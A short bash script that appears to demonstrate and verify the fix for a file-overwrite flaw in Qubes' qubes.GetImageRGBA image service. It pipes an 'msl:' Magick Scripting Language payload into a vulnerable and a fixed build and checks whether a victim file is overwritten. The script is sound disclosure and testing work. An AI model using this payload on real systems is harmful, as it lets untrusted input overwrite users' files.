#!/bin/bash
set -u
cd "$(dirname "$0")"
d=$(mktemp -d /tmp/ovw-XXXXXX)
echo "GraphicsMagick 1.3.42; base = qubes.GetImageRGBA at b7b82087, fixed = qubes.GetImageRGBA at 00a6ad3f"
for s in base fixed; do
  printf 'ORIGINAL-USER-FILE-CONTENT' > "$d/victim.png"
  echo "\$ printf 'ORIGINAL-USER-FILE-CONTENT' > \$d/victim.png    # 26 bytes"
  echo "\$ { printf 'msl:-\n<?xml version=\"1.0\"?>\n<image>\n<read filename=\"xc:white\"/>\n<write filename=\"png:%s/victim.png\"/>\n</image>\n' \"\$d\"; } | ./qubes.GetImageRGBA.$s"
  { printf 'msl:-\n<?xml version="1.0"?>\n<image>\n<read filename="xc:white"/>\n<write filename="png:%s/victim.png"/>\n</image>\n' "$d"; } | ./qubes.GetImageRGBA.$s >/dev/null 2>"$d/err"
  echo "rc=$? stderr: $(tr -d '\n' < "$d/err" | sed 's#/tmp/qimg-[A-Za-z0-9.]*#/tmp/qimg-XXXX#')"
  echo "victim.png: $(wc -c < "$d/victim.png") bytes, first bytes: $(head -c 4 "$d/victim.png" | tr -c '[:print:]' '.')"
  echo
done
rm -rf "$d"
